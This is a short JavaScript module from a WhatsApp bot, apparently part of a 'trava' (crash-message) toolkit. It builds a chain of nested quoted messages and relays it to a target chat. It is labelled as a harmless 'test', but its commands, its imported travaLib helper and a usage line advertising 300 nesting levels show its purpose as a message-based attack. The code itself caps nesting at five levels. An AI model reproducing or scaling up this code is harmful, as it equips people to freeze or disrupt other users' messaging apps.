import { PREFIX } from "../../../config.js";
import { executarTrava, novoId, numero } from "../../../utils/travaLib.js";

const mod = {
  slug: "raiva",
  nome: "raiva",
  async run(sock, jid, opts = {}) {
    const niveis = Math.min(numero(opts, "niveis", 3), 5);
    const autor = sock.user.id;

    let interno = { conversation: "🦠 raiz" };

    for (let i = 0; i < niveis; i++) {
      interno = {
        extendedTextMessage: {
          text: "🦠 nível " + i,
          contextInfo: {
            stanzaId: novoId(),
            participant: autor,
            remoteJid: jid,
            quotedMessage: interno,
          },
        },
      };
    }

    await sock.relayMessage(jid, interno, { messageId: novoId() });
  },
};

export default {
  name: "raiva",
  description: "Teste curto de contexto citado em níveis encadeados.",
  commands: ["raiva", "trava-raiva"],
  usage: `${PREFIX}trava raiva --niveis 300`,
  handle: (ctx) => executarTrava(ctx, mod),
};